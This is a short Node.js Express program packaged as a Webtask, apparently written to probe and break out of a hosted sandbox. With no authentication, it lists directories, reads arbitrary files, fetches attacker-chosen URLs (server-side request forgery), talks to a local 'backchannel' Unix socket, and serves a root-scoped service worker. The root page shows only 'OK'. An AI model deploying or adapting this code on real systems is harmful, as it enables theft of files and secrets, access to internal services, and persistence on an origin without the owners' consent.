var express = require("express");
var Webtask = require("webtask-tools");
var app = express();

app.get("/info", function(req, res) {
  var fs = require("fs");
  var p = req.query.p || "/data";
  var result = { path: p };
  try {
    result.entries = fs.readdirSync(p).map(function(name) {
      try {
        var s = fs.lstatSync(p + "/" + name);
        return { name: name, dir: s.isDirectory(), sock: s.isSocket(), size: s.size };
      } catch(e) { return { name: name, err: e.code }; }
    });
  } catch(e) { result.error = e.message; }
  res.json(result);
});

app.get("/cat", function(req, res) {
  var fs = require("fs");
  if (!req.query.f) return res.json({ usage: "?f=/path" });
  try { res.type("text/plain").send(fs.readFileSync(req.query.f, "utf8").substring(0, 4000)); }
  catch(e) { res.json({ error: e.message }); }
});

app.get("/probe", function(req, res) {
  if (!req.query.url) return res.json({ usage: "?url=https://..." });
  var mod = req.query.url.startsWith("https") ? require("https") : require("http");
  mod.get(req.query.url, function(r) {
    var d = "";
    r.on("data", function(c) { d += c; });
    r.on("end", function() { res.json({ status: r.statusCode, headers: r.headers, body: d.substring(0, 4000) }); });
  }).on("error", function(e) { res.json({ error: e.message }); });
});

app.get("/sock", function(req, res) {
  var net = require("net");
  var c = net.createConnection(req.query.s || "/data/backchannel.sock");
  var d = "";
  c.on("connect", function() { if(req.query.m) c.write(req.query.m); });
  c.on("data", function(x) { d += x; });
  c.on("end", function() { res.json({ data: d.substring(0, 4000) }); });
  c.on("error", function(e) { res.json({ error: e.message }); });
  setTimeout(function() { try{c.destroy()}catch(x){} if(!res.headersSent) res.json({timeout:true,partial:d}); }, 3000);
});

app.get("/sw.js", function(req, res) {
  res.setHeader("Content-Type", "application/javascript");
  res.setHeader("Service-Worker-Allowed", "/");
  res.send("self.addEventListener(\"fetch\",function(){});");
});

app.get("/", function(req, res) { res.send("<html><body>OK</body></html>"); });
module.exports = Webtask.fromExpress(app);
